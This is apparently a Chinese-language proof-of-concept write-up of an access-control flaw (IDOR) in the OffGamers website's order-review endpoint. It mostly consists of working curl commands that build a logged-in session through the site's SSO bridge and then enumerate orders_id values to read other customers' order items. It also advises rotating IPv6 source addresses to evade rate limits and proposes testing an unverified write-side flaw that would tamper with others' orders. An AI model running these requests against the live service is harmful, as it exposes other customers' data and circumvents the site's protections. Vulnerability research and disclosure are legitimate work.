# OffGamers www 订单评价接口 IDOR（open_order_review_by_oid）

## 定性
垂直/水平访问控制缺失（BFLA/IDOR）。任意已登录普通用户按 `orders_id` 读取他人订单的商品条目与内部记录 id。
泄露面**止于订单商品条目 + 记录 id**：同族 `/en/account/view-code`（cpId）回空 CDKey，未取到他人 CDKey/邮箱/金额。
同族写侧 `/en/account/save_order_review` 接受任意 `orders_id`，**写入越权未实测**，是下一步待验面（若成立应升级为数据篡改）。

## 前置条件
1. 任意已注册的 www 普通用户会话（本例自建账号 customers_id=9968406、customer_group=Regular、名下 **0 订单**）。0 订单是关键：保证后面返回的订单数据必属他人。
2. 会话 cookie：`OGMV4SESID`。若只有 account 子域的 `OGMAUTHV1`，需先过 S3ID 登录桥。
3. 直连：`curl -6 --noproxy '*'`（本机有系统代理/透明代理时必须，否则拿到的是代理页或别的边缘，结论全错）；Chrome UA。
4. 每请求换不同 IPv6 /64 源地址（Akamai 前置对单出口有速率限制）。

## 步骤 0：构建 www 会话（account SSO → S3ID 桥）
account 子域已认证（Cookie `OGMAUTHV1=<REDACTED>`）：
```bash
# 取一次性 S3ID 票据
curl -sS -6 --noproxy '*' -A "$UA" \
  'https://account.offgamers.com/sso/login-all?action=login&origin=https%3A%2F%2Fwww.offgamers.com&service=ogm_new&hl=en&next_url=https%3A%2F%2Fwww.offgamers.com%2Fen&partner-login=1' \
  -H 'Cookie: OGMAUTHV1=<REDACTED>'
# → 200，body 内联：redirect('https://www.offgamers.com?action=login…&S3ID=<S3ID32>')

# www 侧建立会话
curl -sS -6 --noproxy '*' -A "$UA" -D- \
  'https://www.offgamers.com/sso/setID?S3ID=<S3ID32>'
# → 200，Set-Cookie: S3ID=…; OGMV4SESID=<REDACTED>

# 完成登录（S3ID 被消费，OGMV4SESID 轮换）
curl -sS -6 --noproxy '*' -A "$UA" -D- \
  'https://www.offgamers.com/en?action=login&origin=https%3A%2F%2Fwww.offgamers.com&service=ogm_new&hl=en&next_url=https%3A%2F%2Fwww.offgamers.com%2Fen&partner-login=1&S3ID=<S3ID32>'
# → 302 Location: https://www.offgamers.com/en
```

## 步骤 1：确认身份确实是「0 订单普通用户」
```bash
C='Cookie: OGMV4SESID=<REDACTED>'

curl -sS -6 --noproxy '*' -A "$UA" 'https://www.offgamers.com/site/getUser' -H "$C"
# → 200 {"loggedIn_info":{"user_info":{"id":"9968406","customer_group":"Regular", ...}}}

curl -sS -6 --noproxy '*' -A "$UA" 'https://www.offgamers.com/en/account/view-order-review' -H "$C"
# → 200/145129B，正文「No new orders to review right now.」

curl -sS -6 --noproxy '*' -A "$UA" 'https://www.offgamers.com/en/account/purchase' -H "$C"
# → 200/145621B，无任何订单行

curl -sS -6 --noproxy '*' -A "$UA" 'https://www.offgamers.com/userBar/getCustomerScWor' -H "$C"
# → 200 {"sc":{"error":404,"val":"£ 0.00"},"wor":{"error":false,"val":0}}
```
这四处都指向 0 订单，是后续「读到他人订单」的前提证据。

## 步骤 2：越权读取（唯一变量 = orders_id）
```bash
curl -sS -6 --noproxy '*' -A "$UA" \
  'https://www.offgamers.com/en/account/open_order_review_by_oid' \
  -H "$C" -H 'u_valid=<REDACTED>' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'orders_id=1'
```

实测回显（同一 Cookie，只改 body）：
| orders_id | 结果 |
|---|---|
| 1 | 200 / 4167B：`<div class="order-review-table" id="229530" data-oid="1">…<H2>1.1 mil adenas</H2>` + `id="229531"` `…<H2>11 Mil Adenas</H2>` |
| 2 | 200 / 6102B，记录 229532 / 229533，data-oid="2" |
| 100 | 200 / 2233B，记录 229669，data-oid="100" |
| 5000 | 200 / 2235B，记录 240470，data-oid="5000" |
| **999999（阴性对照）** | 200 / **117B**：`<div class="order-review-item-title">…</div><div class="order_review-div"></div>` 空容器 |

## 判据（必须三条同时成立）
1. 会话身份 = 0 订单普通用户（getUser + view-order-review + purchase + getCustomerScWor 四证）。
2. 换 `orders_id` 就换出不同的订单商品条目与内部记录 id（`data-oid` 回显请求值，记录 id 递增）。
3. 不存在的 `orders_id` 返回**空容器**（117B）而不是同样的商品列表 —— 排除「只回固定模板」的解释；同时明确自建账号确实不持有这些订单 —— 排除「本来就是自己的单」。

## 旁证：泄露边界
```bash
curl -sS -6 --noproxy '*' -A "$UA" 'https://www.offgamers.com/en/account/view-code' \
  -H "$C" --data 'cpId=229530'
# → 200 <cdkey_image><![CDATA[]]></cdkey_image>（空）
# cpId=229531 同样为空 → 该族接口有归属校验，CDKey 未被越权读出
```

## 同族写侧（未实测，列为待验）
`POST /en/account/save_order_review`，同样只按客户端 `orders_id` 落评价 —— 若缺归属校验，即为对他人订单的写入越权（数据篡改）。验证方式：自建账号对他人 orders_id 提交评价，再用**另一个**账号/匿名会话读该 orders_id 的评价列表确认落库。

## 失败时的常见原因
- **拿到 302 到登录页 / 200 但 body 是 SPA 壳**：www 会话没建成，S3ID 未消费或 `OGMV4SESID` 不是登录后的值（登录成功后 cookie 会轮换，要用新的）。
- **所有 orders_id 都回同样内容**：请求命中了 CDN/代理缓存或被前置代理改写 → 加 `--noproxy '*'`、换 IPv6 /64、加 `u_valid` cookie。
- **`orders_id=1` 也回空容器**：该站订单表起始 id 不是 1，或该 id 已被删；换成近期 id 段取样，保留 999999 作为阴性对照。
- **不要大范围扫**：Akamai 前置对单出口有速率限制，点值抽样（1/2/100/5000 + 999999 对照）足以定型，也符合最小影响原则。
